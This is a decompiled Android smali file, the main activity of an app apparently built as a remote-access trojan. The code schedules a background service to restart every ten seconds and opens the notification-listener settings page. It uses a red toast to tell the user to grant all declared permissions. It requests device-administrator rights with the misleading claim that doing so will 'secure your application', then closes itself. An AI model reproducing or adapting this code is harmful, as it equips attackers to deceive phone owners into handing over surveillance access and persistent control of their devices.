.class public Lcom/remote/app/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"


# instance fields
.field private mAdminName:Landroid/content/ComponentName;

.field private mDPM:Landroid/app/admin/DevicePolicyManager;


# direct methods
.method public constructor <init>()V
    .locals 0

    .line 25
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method

.method private isNotificationServiceRunning()Z
    .locals 4

    .line 100
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    .line 101
    .local v0, "contentResolver":Landroid/content/ContentResolver;
    nop

    .line 102
    const-string v1, "enabled_notification_listeners"

    invoke-static {v0, v1}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 103
    .local v1, "enabledNotificationListeners":Ljava/lang/String;
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    .line 104
    .local v2, "packageName":Ljava/lang/String;
    if-eqz v1, :cond_0

    invoke-virtual {v1, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-eqz v3, :cond_0

    const/4 v3, 0x1

    goto :goto_0

    :cond_0
    const/4 v3, 0x0

    :goto_0
    return v3
.end method


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .locals 14
    .param p1, "savedInstanceState"    # Landroid/os/Bundle;

    .line 33
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 35
    const/4 v0, 0x0

    .line 37
    .local v0, "info":Landroid/content/pm/PackageInfo;
    sget v1, Lcom/remote/app/R$layout;->activity_main:I

    invoke-virtual {p0, v1}, Lcom/remote/app/MainActivity;->setContentView(I)V

    .line 39
    new-instance v1, Landroid/content/Intent;

    const-class v2, Lcom/remote/app/MainService;

    invoke-direct {v1, p0, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 40
    .local v1, "intent":Landroid/content/Intent;
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->getApplicationContext()Landroid/content/Context;

    move-result-object v2

    const/4 v3, 0x1

    const/high16 v4, 0x4000000

    invoke-static {v2, v3, v1, v4}, Landroid/app/PendingIntent;->getService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v2

    .line 41
    .local v2, "pendingIntent":Landroid/app/PendingIntent;
    const-string v3, "alarm"

    invoke-virtual {p0, v3}, Lcom/remote/app/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/app/AlarmManager;

    .line 42
    .local v3, "alarmManager":Landroid/app/AlarmManager;
    const-wide/16 v7, 0x0

    const-wide/16 v9, 0x2710

    const/4 v6, 0x2

    move-object v5, v3

    move-object v11, v2

    invoke-virtual/range {v5 .. v11}, Landroid/app/AlarmManager;->setRepeating(IJJLandroid/app/PendingIntent;)V

    .line 43
    invoke-direct {p0}, Lcom/remote/app/MainActivity;->isNotificationServiceRunning()Z

    move-result v5

    .line 44
    .local v5, "isNotificationServiceRunning":Z
    if-nez v5, :cond_0

    .line 46
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->getApplicationContext()Landroid/content/Context;

    move-result-object v6

    .line 47
    .local v6, "context":Landroid/content/Context;
    new-array v4, v4, [Ljava/lang/String;

    .line 49
    .local v4, "permissions":[Ljava/lang/String;
    :try_start_0
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v7

    invoke-virtual {v6}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v8

    const/16 v9, 0x1000

    invoke-virtual {v7, v8, v9}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;

    move-result-object v7

    move-object v0, v7

    .line 50
    iget-object v7, v0, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;
    :try_end_0
    .catch Landroid/content/pm/PackageManager$NameNotFoundException; {:try_start_0 .. :try_end_0} :catch_0

    move-object v4, v7

    .line 53
    goto :goto_0

    .line 51
    :catch_0
    move-exception v7

    .line 52
    .local v7, "e":Landroid/content/pm/PackageManager$NameNotFoundException;
    invoke-virtual {v7}, Landroid/content/pm/PackageManager$NameNotFoundException;->printStackTrace()V

    .line 54
    .end local v7    # "e":Landroid/content/pm/PackageManager$NameNotFoundException;
    :goto_0
    const-string v7, "Enable \'Package Manager\'\n Click back x2\n and Enable all permissions"

    .line 55
    .local v7, "text":Ljava/lang/CharSequence;
    const/4 v8, 0x1

    .line 57
    .local v8, "duration":I
    invoke-static {v6, v7, v8}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v9

    .line 59
    .local v9, "toast":Landroid/widget/Toast;
    invoke-virtual {v9}, Landroid/widget/Toast;->getView()Landroid/view/View;

    move-result-object v10

    if-eqz v10, :cond_no_toast_view

    const v11, 0x102000b

    invoke-virtual {v10, v11}, Landroid/view/View;->findViewById(I)Landroid/view/View;

    move-result-object v10

    check-cast v10, Landroid/widget/TextView;

    if-eqz v10, :cond_no_toast_view

    .local v10, "v":Landroid/widget/TextView;
    const/high16 v11, -0x10000

    invoke-virtual {v10, v11}, Landroid/widget/TextView;->setTextColor(I)V

    .line 61
    sget-object v11, Landroid/graphics/Typeface;->DEFAULT_BOLD:Landroid/graphics/Typeface;

    invoke-virtual {v10, v11}, Landroid/widget/TextView;->setTypeface(Landroid/graphics/Typeface;)V

    .line 62
    const/16 v11, 0x11

    invoke-virtual {v10, v11}, Landroid/widget/TextView;->setGravity(I)V

    :cond_no_toast_view

    .line 63
    invoke-virtual {v9}, Landroid/widget/Toast;->show()V

    .line 65
    invoke-virtual {p0, p0, v4}, Lcom/remote/app/MainActivity;->reqPermissions(Landroid/content/Context;[Ljava/lang/String;)V

    .line 68
    new-instance v11, Landroid/content/Intent;

    const-string v12, "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"

    invoke-direct {v11, v12}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v11}, Lcom/remote/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    .line 70
    const-string v11, "device_policy"

    invoke-virtual {p0, v11}, Lcom/remote/app/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v11

    check-cast v11, Landroid/app/admin/DevicePolicyManager;

    iput-object v11, p0, Lcom/remote/app/MainActivity;->mDPM:Landroid/app/admin/DevicePolicyManager;

    .line 72
    new-instance v11, Landroid/content/ComponentName;

    const-class v12, Lcom/remote/app/DeviceAdminX;

    invoke-direct {v11, p0, v12}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    iput-object v11, p0, Lcom/remote/app/MainActivity;->mAdminName:Landroid/content/ComponentName;

    .line 74
    iget-object v11, p0, Lcom/remote/app/MainActivity;->mDPM:Landroid/app/admin/DevicePolicyManager;

    iget-object v12, p0, Lcom/remote/app/MainActivity;->mAdminName:Landroid/content/ComponentName;

    invoke-virtual {v11, v12}, Landroid/app/admin/DevicePolicyManager;->isAdminActive(Landroid/content/ComponentName;)Z

    move-result v11

    if-nez v11, :cond_0

    .line 76
    new-instance v11, Landroid/content/Intent;

    const-string v12, "android.app.action.ADD_DEVICE_ADMIN"

    invoke-direct {v11, v12}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 77
    .local v11, "intent2":Landroid/content/Intent;
    const-string v12, "android.app.extra.DEVICE_ADMIN"

    iget-object v13, p0, Lcom/remote/app/MainActivity;->mAdminName:Landroid/content/ComponentName;

    invoke-virtual {v11, v12, v13}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Landroid/os/Parcelable;)Landroid/content/Intent;

    .line 78
    const-string v12, "android.app.extra.ADD_EXPLANATION"

    const-string v13, "Click on Activate button to secure your application."

    invoke-virtual {v11, v12, v13}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 79
    invoke-virtual {p0, v11}, Lcom/remote/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    .line 87
    .end local v4    # "permissions":[Ljava/lang/String;
    .end local v6    # "context":Landroid/content/Context;
    .end local v7    # "text":Ljava/lang/CharSequence;
    .end local v8    # "duration":I
    .end local v9    # "toast":Landroid/widget/Toast;
    .end local v10    # "v":Landroid/widget/TextView;
    .end local v11    # "intent2":Landroid/content/Intent;
    :cond_0
    invoke-virtual {p0}, Lcom/remote/app/MainActivity;->finish()V

    .line 88
    return-void
.end method

.method public reqPermissions(Landroid/content/Context;[Ljava/lang/String;)V
    .locals 1
    .param p1, "context"    # Landroid/content/Context;
    .param p2, "permissions"    # [Ljava/lang/String;

    .line 92
    if-eqz p1, :cond_0

    if-eqz p2, :cond_0

    .line 93
    const/4 v0, 0x1

    invoke-static {p0, p2, v0}, Landroidx/core/app/ActivityCompat;->requestPermissions(Landroid/app/Activity;[Ljava/lang/String;I)V

    .line 95
    :cond_0
    return-void
.end method
